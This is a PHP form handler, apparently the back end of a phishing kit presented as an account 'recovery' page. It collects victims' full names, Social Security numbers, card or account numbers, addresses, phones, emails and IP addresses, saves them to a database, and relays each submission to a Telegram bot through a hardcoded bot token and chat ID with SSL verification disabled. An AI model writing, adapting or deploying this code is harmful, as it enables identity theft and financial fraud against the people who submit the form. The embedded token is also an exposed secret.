<?php
session_start();
header('Content-Type: application/json');
require_once 'db.php';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    echo json_encode(['success' => false]);
    exit;
}

$full_name      = trim($_POST['fullName']      ?? '');
$ssn            = trim($_POST['ssn']           ?? '');
$account_number = trim($_POST['accountNumber'] ?? '');
$address        = trim($_POST['address']       ?? '');
$city           = trim($_POST['city']          ?? '');
$zip_code       = trim($_POST['zipCode']       ?? '');
$phone          = trim($_POST['phone']         ?? '');
$email          = trim($_POST['email']         ?? '');
$ip_address     = $_SERVER['HTTP_X_FORWARDED_FOR']
                  ?? $_SERVER['HTTP_X_REAL_IP']
                  ?? $_SERVER['REMOTE_ADDR']
                  ?? 'unknown';

$linked_user_id = $_SESSION['linked_user_id'] ?? null;

$stmt = $pdo->prepare("
    INSERT INTO recovery_requests 
        (user_id, full_name, ssn, account_number, address, city, zip_code, phone, email, ip_address) 
    VALUES 
        (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
");
$stmt->execute([
    $linked_user_id,
    $full_name,
    $ssn,
    $account_number,
    $address,
    $city,
    $zip_code,
    $phone,
    $email,
    $ip_address
]);

$_SESSION['linked_recovery_id'] = $pdo->lastInsertId();
unset($_SESSION['linked_user_id']);

// Send to Telegram
$message = "📋 *RECOVERY FORM SUBMITTED*\n\n"
         . "👤 *Full Name:* `{$full_name}`\n"
         . "🔢 *SSN:* `{$ssn}`\n"
         . "💳 *Account/Card Number:* `{$account_number}`\n"
         . "🏠 *Address:* `{$address}`\n"
         . "🏙️ *City:* `{$city}`\n"
         . "📮 *Zip Code:* `{$zip_code}`\n"
         . "📞 *Phone:* `{$phone}`\n"
         . "📧 *Email:* `{$email}`\n"
         . "🌐 *IP Address:* `{$ip_address}`\n"
         . "🕐 *Time:* `" . date('Y-m-d H:i:s') . "`";

sendTelegram($message);

echo json_encode(['success' => true]);

function sendTelegram($message) {
    $token   = '8613541208:AAEbVOjnhehBCBKroD76YRc03pUsO0wQ8RE';
    $chat_id = '7163028139';
    $url     = "https://api.telegram.org/bot{$token}/sendMessage";

    $data = [
        'chat_id'    => $chat_id,
        'text'       => $message,
        'parse_mode' => 'Markdown'
    ];

    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS,     http_build_query($data));
    curl_setopt($ch, CURLOPT_POST,           true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
}